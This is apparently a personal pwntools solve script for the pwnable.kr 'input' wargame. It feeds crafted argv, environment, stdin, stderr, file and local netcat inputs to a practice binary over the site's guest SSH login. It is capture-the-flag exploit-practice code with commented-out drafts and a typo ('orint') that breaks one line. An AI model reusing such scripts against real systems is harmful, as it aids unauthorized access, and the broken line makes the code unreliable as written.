import argparse
from pwn import *

_p = argparse.ArgumentParser()
_p.add_argument('-d', action="store_true")
_p.add_argument('-r', action="store_true")
args = _p.parse_args()

context.terminal = ['tmux', 'splitw', '-v', '-p', '90']

PROG = './input'
elf = ELF(PROG)
gdb_script = ''

def start():
    if args.r:
        _ssh = ssh('input2', 'pwnable.kr', 2222, 'guest')
        return _ssh
    elif args.d:
        return gdb.debug(PROG, gdb_script)
    else:
        return process(PROG)

### ------------------ EXPLOIT ------------------ ###

s = start()

# Make tmp directory

# stderr input
#stderr = open('err', 'w+b')
#stderr.write(b'\x00\x0a\x02\xff')
#stderr.close()
_stderr = ['python', '-c', r"f = open('err', 'w+b'); f.write(b'\x00\x0a\x02\xff'); f.close()"]
#s.process(_stderr)
#s.process(['printf', r"'\x00\x0a\x02\xff'"], stdout='/tmp/me3/err')

# file
#f = open('\x0a', 'w+b')
#f.write(b'\x00\x00\x00\x00')
#f.close()
_file = ['python', '-c', r"f = open('\x0a', 'w+b'); f.write(b'\x00\x00\x00\x00'); f.close()"]
#s.process(['printf', r"'\x00\x00\x00\x00'"], stdout='/tmp/me3/\x0a')

_proc = [PROG] + [f'argv[{i}]' for i in range(1, ord('A'))]
_proc += ['\x00', '\x20\x0a\x0d', '1200']
_proc += ['pad' for _ in range(100-len(_proc))]
r = s.process(_proc, env={'\xde\xad\xbe\xef':'\xca\xfe\xba\xbe'}, stderr='/tmp/me3/err')
#r = process(_proc, env={'\xde\xad\xbe\xef':'\xca\xfe\xba\xbe'}, stderr=open('err', 'r+b'))

# stdio
r.send(b'\x00\x0a\x00\xff')
r.interactive()
orint(r.recvuntil(b'Stage 2'))

# network
nc = s.process(['nc', '127.0.0.1', '1200'])
nc.send(b'\xde\xad\xbe\xef')

r.interactive()
# Mommy! I learned how to pass various input in Linux :)

# ended up creating a python solve file in /tmp/me3 to run this
